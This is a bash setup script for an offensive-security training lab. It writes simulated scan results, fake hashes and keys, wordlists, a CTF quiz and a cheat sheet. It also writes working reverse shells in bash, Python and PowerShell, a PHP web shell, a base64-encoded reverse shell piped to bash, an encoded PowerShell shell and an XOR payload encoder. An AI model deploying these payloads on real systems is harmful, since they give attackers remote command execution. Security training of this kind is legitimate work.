#!/bin/bash
set -euo pipefail

# ==============================================
# RED TEAM CLI BOOTCAMP - TIER 1
# Linux Command Line Fundamentals for Offensive Security
# ==============================================

echo "╔══════════════════════════════════════════════════════════╗"
echo "║        RED TEAM CLI BOOTCAMP - ENVIRONMENT SETUP         ║"
echo "╚══════════════════════════════════════════════════════════╝"
echo ""

# Anchor to execution directory
BASE="$(cd "$(dirname "$0")" && pwd)"
echo "[+] Creating lab environment in: $BASE"

# Directory structure
TARGETS="$BASE/targets"
LOOT="$BASE/loot"
TOOLS="$BASE/tools"
SCANS="$BASE/scans"
EXPLOITS="$BASE/exploits"
PIVOTING="$BASE/pivoting"
OBFUSCATION="$BASE/obfuscation"
TEMP="$BASE/temp"

# Create directory structure
mkdir -p "$TARGETS" "$LOOT" "$TOOLS" "$SCANS" "$EXPLOITS" "$PIVOTING" "$OBFUSCATION" "$TEMP"

echo "[+] Directory structure created"
echo "    targets/     - Simulated target systems and services"
echo "    loot/        - Extracted credentials, data, and findings"
echo "    tools/       - Custom tools and scripts"
echo "    scans/       - Network and vulnerability scan results"
echo "    exploits/    - Proof-of-concept exploit code"
echo "    pivoting/    - Pivot configuration and tunnel setups"
echo "    obfuscation/ - Obfuscated payloads and evasion techniques"
echo "    temp/        - Temporary working directory"

# ==============================================
# TARGET SYSTEMS DATA
# ==============================================
echo ""
echo "[+] Creating simulated target data..."

# Create network target list
cat > "$TARGETS/network_targets.txt" << 'EOF'
# Internal Network Reconnaissance Targets
# =======================================
10.10.1.1     - Gateway Router
10.10.1.10    - Domain Controller (DC01)
10.10.1.15    - File Server (FS01)
10.10.1.20    - Web Server (WEB01)
10.10.1.25    - Database Server (DB01)
10.10.1.30    - Mail Server (MAIL01)
10.10.1.50-100- Workstation Range
10.10.2.1     - Development Server
10.10.2.10    - Backup Server
10.10.3.1     - DMZ Web Server
192.168.1.100 - Compromised Host (JUMP01)
172.16.0.5    - External Target
EOF

# Create service mapping
cat > "$TARGETS/services.txt" << 'EOF'
10.10.1.10:53 - DNS Service
10.10.1.10:88 - Kerberos
10.10.1.10:389 - LDAP
10.10.1.10:445 - SMB
10.10.1.15:21 - FTP
10.10.1.15:22 - SSH
10.10.1.15:445 - SMB
10.10.1.20:80 - HTTP
10.10.1.20:443 - HTTPS
10.10.1.20:8080 - HTTP Proxy
10.10.1.25:1433 - MSSQL
10.10.1.25:3306 - MySQL
10.10.1.30:25 - SMTP
10.10.1.30:110 - POP3
10.10.1.30:143 - IMAP
10.10.1.50:3389 - RDP
10.10.2.1:22 - SSH (Dev)
10.10.2.1:3000 - Node.js App
10.10.3.1:80 - HTTP (DMZ)
10.10.3.1:443 - HTTPS (DMZ)
192.168.1.100:4444 - C2 Listener
EOF

# Create user lists for brute forcing
cat > "$TARGETS/usernames.txt" << 'EOF'
admin
administrator
root
user
test
guest
backup
oracle
sqladmin
webadmin
ftpuser
jenkins
git
docker
EOF

cat > "$TARGETS/passwords.txt" << 'EOF'
password
Password123
admin123
Welcome1
letmein
qwerty
123456
password123
Summer2024!
Winter2023
Fall2023!
Spring2024
P@ssw0rd
P@ssw0rd123
Admin@123
EOF

# Create SSH known hosts file (simulating compromised data)
cat > "$TARGETS/ssh_known_hosts" << 'EOF'
10.10.1.10 ssh-rsa AAAAB3NzaC1yc2EAAAADAQABAAABAQDJn7k...
10.10.1.15 ssh-rsa AAAAB3NzaC1yc2EAAAADAQABAAABAQC8...
10.10.1.20 ssh-rsa AAAAB3NzaC1yc2EAAAADAQABAAABAQDv...
10.10.2.1 ssh-rsa AAAAB3NzaC1yc2EAAAADAQABAAABAQCe...
EOF

# ==============================================
# SCAN RESULTS (Simulated nmap/outputs)
# ==============================================
echo "[+] Creating simulated scan results..."

# Simulated nmap scan
cat > "$SCANS/nmap_initial.txt" << 'EOF'
Starting Nmap 7.94SVN ( https://nmap.org )
Nmap scan report for 10.10.1.20
Host is up (0.0023s latency).

PORT     STATE SERVICE     VERSION
22/tcp   open  ssh         OpenSSH 8.9p1 Ubuntu 3ubuntu0.4
80/tcp   open  http        Apache httpd 2.4.52
443/tcp  open  ssl/http    Apache httpd 2.4.52
8080/tcp open  http-proxy  Squid http proxy 5.7
3306/tcp open  mysql       MySQL 8.0.33

Nmap scan report for 10.10.1.25
Host is up (0.0031s latency).

PORT     STATE SERVICE  VERSION
1433/tcp open  ms-sql   Microsoft SQL Server 2019
3389/tcp open  ms-wbt-server Microsoft Terminal Services
5985/tcp open  http     Microsoft HTTPAPI httpd 2.0

Nmap scan report for 10.10.1.30
Host is up (0.0045s latency).

PORT    STATE SERVICE VERSION
25/tcp  open  smtp    Postfix smtpd
110/tcp open  pop3    Dovecot pop3d
143/tcp open  imap    Dovecot imapd
465/tcp open  smtps   Postfix smtpd
587/tcp open  submission Postfix smtpd
993/tcp open  imaps   Dovecot imapd
995/tcp open  pop3s   Dovecot pop3d
EOF

# Simulated vulnerability scan
cat > "$SCANS/vuln_scan.csv" << 'EOF'
IP,Port,Service,Vulnerability,CVSS,Exploit Available
10.10.1.20,80,Apache, CVE-2021-41773,7.5,Yes
10.10.1.20,443,Apache, CVE-2021-42013,7.5,Yes
10.10.1.20,8080,Squid, CVE-2022-41318,8.8,Yes
10.10.1.25,1433,MSSQL, CVE-2020-0618,8.8,Yes
10.10.1.25,3389,RDP, CVE-2019-0708,9.8,Yes
10.10.1.30,25,SMTP, CVE-2020-28018,5.4,No
10.10.1.10,445,SMB, CVE-2017-0143,8.1,Yes
10.10.1.15,21,FTP, CVE-2020-9273,7.5,Yes
EOF

# ==============================================
# LOOT DATA (Simulating found credentials/data)
# ==============================================
echo "[+] Creating simulated loot data..."

# Password hashes (simulating dumped SAM/Linux shadow)
cat > "$LOOT/hashes.txt" << 'EOF'
# Windows NTLM Hashes
Administrator:500:aad3b435b51404eeaad3b435b51404ee:31d6cfe0d16ae931b73c59d7e0c089c0:::
Guest:501:aad3b435b51404eeaad3b435b51404ee:31d6cfe0d16ae931b73c59d7e0c089c0:::
svc_sql:1001:aad3b435b51404eeaad3b435b51404ee:64f12cddaa88057e06a81b54e73b949b:::
webadmin:1002:aad3b435b51404eeaad3b435b51404ee:8846f7eaee8fb117ad06bdd830b7586c:::

# Linux Shadow Hashes
root:$6$rounds=656000$H4uY2pQ9zTOONBVp$X0v3Vn.:0:0:99999:7:::
www-data:$6$rounds=656000$abcdefghijklmnop$A1b2C3d4E5f6G7h8:0:0:99999:7:::
backup:$1$salt1234$XPTgBzCbYFp5PdVI8jC0F/:1001:1001:,,,:/home/backup:/bin/bash
jenkins:$y$j9T$9c8v7b6n5m4l3k2j1i0h$gGfFeEdDcCbBaA987654321ZzYyXxWwVvUu:1002:1002:,,,:/var/lib/jenkins:/bin/bash
EOF

# API keys and tokens found
cat > "$LOOT/api_keys.txt" << 'EOF'
# AWS Credentials
AWS_ACCESS_KEY_ID=AKIAIOSFODNN7EXAMPLE
AWS_SECRET_ACCESS_KEY=wJalrXUtnFEMI/K7MDENG/bPxRfiCYEXAMPLEKEY

# GitHub Tokens
github_pat_11AB234CD56ef78gh90ij12_34xyz789a1b2c3d4e5f6g7h8i9j0k1l2m3n4o5p6

# Slack Webhook
https://hooks.slack.com/services/T12345678/B12345678/abcdefghijklmnopqrstuvwx

# JWT Token
eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJzdWIiOiIxMjM0NTY3ODkwIiwibmFtZSI6IlJlZCBUZWFtIFRyYWluZWUiLCJpYXQiOjE1MTYyMzkwMjJ9.SflKxwRJSMeKKF2QT4fwpMeJf36POk6yJV_adQssw5c
EOF

# Network information
cat > "$LOOT/network_info.txt" << 'EOF'
# Internal Network Routes
10.10.1.0/24 - Primary Internal Network
10.10.2.0/24 - Development Network
10.10.3.0/24 - DMZ Network
192.168.1.0/24 - Jump Host Network
172.16.0.0/16 - External Partner Network

# DNS Servers
10.10.1.10 - Primary DNS
10.10.1.11 - Secondary DNS
8.8.8.8 - External DNS

# Domain Information
Domain: CORP.LOCAL
Forest: CORP.LOCAL
Domain Controllers: DC01.CORP.LOCAL (10.10.1.10)
EOF

# ==============================================
# TOOLS AND EXPLOITS
# ==============================================
echo "[+] Creating tools and exploit examples..."

# Simple port scanner script
cat > "$TOOLS/port_scanner.sh" << 'EOF'
#!/bin/bash
# Basic port scanner for Red Team operations
# Usage: ./port_scanner.sh <target_ip> <port_range>

TARGET=$1
PORTS=$2

echo "Scanning $TARGET..."
for port in $(seq $PORTS); do
  timeout 1 bash -c "echo >/dev/tcp/$TARGET/$port" 2>/dev/null && 
    echo "Port $port: OPEN" ||
    echo "Port $port: CLOSED"
done
EOF

chmod +x "$TOOLS/port_scanner.sh"

# Simple reverse shell in multiple languages
mkdir -p "$EXPLOITS/reverse_shells"

cat > "$EXPLOITS/reverse_shells/bash_reverse.sh" << 'EOF'
#!/bin/bash
# Bash reverse shell
# Usage: Replace IP and PORT below
bash -i >& /dev/tcp/10.10.1.100/4444 0>&1
EOF

cat > "$EXPLOITS/reverse_shells/python_reverse.py" << 'EOF'
#!/usr/bin/python3
# Python reverse shell
import socket,subprocess,os
s=socket.socket(socket.AF_INET,socket.SOCK_STREAM)
s.connect(("10.10.1.100",4444))
os.dup2(s.fileno(),0)
os.dup2(s.fileno(),1)
os.dup2(s.fileno(),2)
p=subprocess.call(["/bin/sh","-i"])
EOF

cat > "$EXPLOITS/reverse_shells/powershell_reverse.ps1" << 'EOF'
# PowerShell reverse shell
$client = New-Object System.Net.Sockets.TCPClient('10.10.1.100',4444)
$stream = $client.GetStream()
[byte[]]$bytes = 0..65535|%{0}
while(($i = $stream.Read($bytes, 0, $bytes.Length)) -ne 0){
    $data = (New-Object -TypeName System.Text.ASCIIEncoding).GetString($bytes,0, $i)
    $sendback = (iex $data 2>&1 | Out-String)
    $sendback2 = $sendback + 'PS ' + (pwd).Path + '> '
    $sendbyte = ([text.encoding]::ASCII).GetBytes($sendback2)
    $stream.Write($sendbyte,0,$sendbyte.Length)
    $stream.Flush()
}
$client.Close()
EOF

# Web shell example
cat > "$EXPLOITS/webshell.php" << 'EOF'
<?php
// Simple PHP web shell
if(isset($_REQUEST['cmd'])){
    echo "<pre>";
    $cmd = ($_REQUEST['cmd']);
    system($cmd);
    echo "</pre>";
    die;
}
?>
<form method="POST">
<input type="text" name="cmd" size="50">
<input type="submit" value="Execute">
</form>
EOF

# ==============================================
# PIVOTING SETUPS
# ==============================================
echo "[+] Creating pivot configurations..."

# SSH pivot examples
cat > "$PIVOTING/ssh_pivot.sh" << 'EOF'
#!/bin/bash
# SSH Port Forwarding Examples

# Local Port Forward (access remote service locally)
# ssh -L 8080:internal_host:80 user@jump_host

# Remote Port Forward (expose local service remotely)
# ssh -R 2222:localhost:22 user@external_host

# Dynamic SOCKS Proxy
# ssh -D 1080 user@jump_host

# Multi-hop through bastion
# ssh -J user1@bastion1,user2@bastion2 user3@target_host

echo "SSH Pivot Commands:"
echo "1. Local forward:  ssh -L LOCAL_PORT:TARGET_IP:TARGET_PORT USER@JUMP_HOST"
echo "2. Remote forward: ssh -R REMOTE_PORT:LOCAL_IP:LOCAL_PORT USER@EXTERNAL_HOST"
echo "3. Dynamic proxy:  ssh -D SOCKS_PORT USER@JUMP_HOST"
echo "4. Jump host:      ssh -J USER@BASTION USER@TARGET"
EOF

chmod +x "$PIVOTING/ssh_pivot.sh"

# Chisel examples (common pivot tool)
cat > "$PIVOTING/chisel_commands.txt" << 'EOF'
# Chisel Pivoting Examples

# Server setup (on compromised host)
# ./chisel server -p 8080 --reverse

# Client setup (on attacker machine)
# Forward remote port to local: ./chisel client SERVER_IP:8080 R:LOCAL_PORT:TARGET_IP:TARGET_PORT
# Create SOCKS proxy: ./chisel client SERVER_IP:8080 socks
EOF

# ==============================================
# OBFUSCATION TECHNIQUES
# ==============================================
echo "[+] Creating obfuscation examples..."

# Base64 encoded payloads
cat > "$OBFUSCATION/base64_payload.txt" << 'EOF'
# Base64 encoded reverse shell
echo "YmFzaCAtaSA+JiAvZGV2L3RjcC8xMC4xMC4xLjEwMC80NDQ0IDA+JjEK" | base64 -d | bash

# Base64 encoded PowerShell
powershell -EncodedCommand JABjAGwAaQBlAG4AdAAgAD0AIABOAGUAdwAtAE8AYgBqAGUAYwB0ACAAUwB5AHMAdABlAG0ALgBOAGUAdAAuAFMAbwBjAGsAZQB0AHMALgBUAEMAUABDAGwAaQBlAG4AdAAoACcAMQAwAC4AMQAwAC4AMQAuADEAMAAwACcALAA0ADQANAA0ACQA7ACQAcwB0AHIAZQBhAG0AIAA9ACAAJABjAGwAaQBlAG4AdAAuAEcAZQB0AFMAdAByAGUAYQBtACgAKQA7AFsAYgB5AHQAZQBbAF0AXQAkAGIAeQB0AGUAcwAgAD0AIAAwAC4ALgA2ADUANQAzADUAfAAlAHsAMAB9ADsAdwBoAGkAbABlACgAKAAkAGkAIAA9ACAAJABzAHQAcgBlAGEAbQAuAFIAZQBhAGQAKAAkAGIAeQB0AGUAcwAsACAAMAAsACAAJABiAHkAdABlAHMALgBMAGUAbgBnAHQAaAApACkAIAAtAG4AZQAgADAAKQB7ADsAJABkAGEAdABhACAAPQAgACgATgBlAHcALQBPAGIAagBlAGMAdAAgAC0AVAB5AHAAZQBOAGEAbQBlACAAUwB5AHMAdABlAG0ALgBUAGUAeAB0AC4AQQBTAEMASQBJAEUAbgBjAG8AZABpAG4AZwApAC4ARwBlAHQAUwB0AHIAaQBuAGcAKAAkAGIAeQB0AGUAcwAsADAALAAgACQAaQApADsAJABzAGUAbgBkAGIAYQBjAGsAIAA9ACAAKABpAGUAeAAgACQAZABhAHQAYQAgADIAPgAmADEAIAB8ACAATwB1AHQALQBTAHQAcgBpAG4AZwAgACkAOwAkAHMAZQBuAGQAYgBhAGMAawAyACAAPQAgACQAcwBlAG4AZABiAGEAYwBrACAAKwAgACcAUwAgACcAIAArACAAKABwAHcAZAApAC4AUABhAHQAaAAgACsAIAAnAD4AIAAnADsAJABzAGUAbgBkAGIAeQB0AGUAIAA9ACAAKABbAHQAZQB4AHQALgBlAG4AYwBvAGQAaQBuAGcAXQA6ADoAQQBTAEMASQBJACkALgBHAGUAdABCAHkAdABlAHMAKAAkAHMAZQBuAGQAYgBhAGMAawAyACkAOwAkAHMAdAByAGUAYQBtAC4AVwByAGkAdABlACgAJABzAGUAbgBkAGIAeQB0AGUALAAwACwAJABzAGUAbgBkAGIAeQB0AGUALgBMAGUAbgBnAHQAaAApADsAJABzAHQAcgBlAGEAbQAuAEYAbAB1AHMAaAAoACkAfQA7ACQAYwBsAGkAZQBuAHQALgBDAGwAbwBzAGUAKAApAA==
EOF

# XOR encryption example
cat > "$OBFUSCATION/xor_encoder.py" << 'EOF'
#!/usr/bin/python3
# Simple XOR encoder for payload obfuscation

import sys

def xor_encrypt(data, key):
    return ''.join(chr(ord(c) ^ key) for c in data)

if __name__ == "__main__":
    if len(sys.argv) != 3:
        print(f"Usage: {sys.argv[0]} <payload_file> <key>")
        sys.exit(1)
    
    with open(sys.argv[1], 'r') as f:
        payload = f.read()
    
    key = int(sys.argv[2])
    encrypted = xor_encrypt(payload, key)
    
    print(f"XOR Encrypted (key={key}):")
    print(repr(encrypted))
EOF

chmod +x "$OBFUSCATION/xor_encoder.py"

# ==============================================
# ADDITIONAL TRAINING FILES
# ==============================================

# Create a "capture the flag" style challenge file
cat > "$BASE/ctf_challenge.txt" << 'EOF'
╔══════════════════════════════════════════════════════════╗
║                  RED TEAM CTF CHALLENGE                  ║
╚══════════════════════════════════════════════════════════╝

Find the following flags by exploring the directory structure:

FLAG 1: Find the IP address of the Domain Controller
FLAG 2: What service is running on port 8080 of 10.10.1.20?
FLAG 3: What is the CVSS score for CVE-2019-0708?
FLAG 4: What is the NTLM hash for the webadmin user?
FLAG 5: What is the first password in the password list?
FLAG 6: What is the AWS Access Key ID found in the loot?
FLAG 7: What network is the Jump Host in?
FLAG 8: What is the command for a bash reverse shell?
FLAG 9: What port is MySQL running on?
FLAG 10: What is the domain name in the network info?

Bonus: Create a combined target list of all unique IPs from all files.
EOF

# Create a command cheat sheet
cat > "$BASE/command_cheat_sheet.txt" << 'EOF'
╔══════════════════════════════════════════════════════════╗
║               RED TEAM LINUX COMMAND CHEAT SHEET         ║
╚══════════════════════════════════════════════════════════╝

FILE OPERATIONS:
  ls -la                    List all files with details
  find . -type f -name "*.txt"  Find files by name
  grep "pattern" file      Search for text in file
  cat file                 Display file content
  head/tail file          Show first/last lines
  less/more file          Page through file
  wc -l file              Count lines in file
  sort file               Sort file content
  uniq file               Remove duplicates
  cut -d: -f1 file        Extract first field separated by :

TEXT PROCESSING:
  grep -i "keyword"       Case-insensitive search
  grep -v "exclude"       Exclude lines with pattern
  awk '{print $1}'        Print first column
  sed 's/find/replace/g'  Find and replace text
  tr 'a-z' 'A-Z'          Translate characters

NETWORK COMMANDS:
  netstat -tulpn          Show listening ports
  ss -tulpn               Modern socket statistics
  curl http://target      HTTP requests
  wget url                Download files
  nc -zv target port      Test port connectivity
  dig domain              DNS lookup
  hostname                Show system name

PERMISSIONS:
  chmod +x file           Make file executable
  chown user:group file   Change ownership
  id                      Show user/group IDs
  sudo command            Run as superuser

ARCHIVES:
  tar -czf archive.tar.gz folder   Create compressed archive
  tar -xzf archive.tar.gz          Extract compressed archive
  zip -r archive.zip folder        Create zip archive
  unzip archive.zip                Extract zip archive

PROCESS MANAGEMENT:
  ps aux                  Show all processes
  top/htop                Process monitor
  kill PID                Terminate process
  pkill name              Kill process by name

INFORMATION GATHERING:
  uname -a                System information
  lsb_release -a          Linux distribution info
  ifconfig/ip addr        Network interface info
  df -h                   Disk space usage
  free -h                 Memory usage

RED TEAM SPECIFIC:
  strings file            Extract printable strings
  base64 file             Encode/decode base64
  md5sum/sha256sum file   Calculate file hashes
  xxd file                Hex dump of file
  file filename           Determine file type
EOF

echo ""
echo "╔══════════════════════════════════════════════════════════╗"
echo "║                     SETUP COMPLETE!                      ║"
echo "╚══════════════════════════════════════════════════════════╝"
echo ""
echo "Lab environment created in: $BASE"
echo ""
echo "Next steps:"
echo "1. Review the created directory structure"
echo "2. Read 'student_instructions.txt' for the exercise"
echo "3. Complete the CTF challenge in 'ctf_challenge.txt'"
echo "4. Use the 'command_cheat_sheet.txt' as reference"
echo ""
echo "Happy hacking! Remember: Always operate within authorized scope."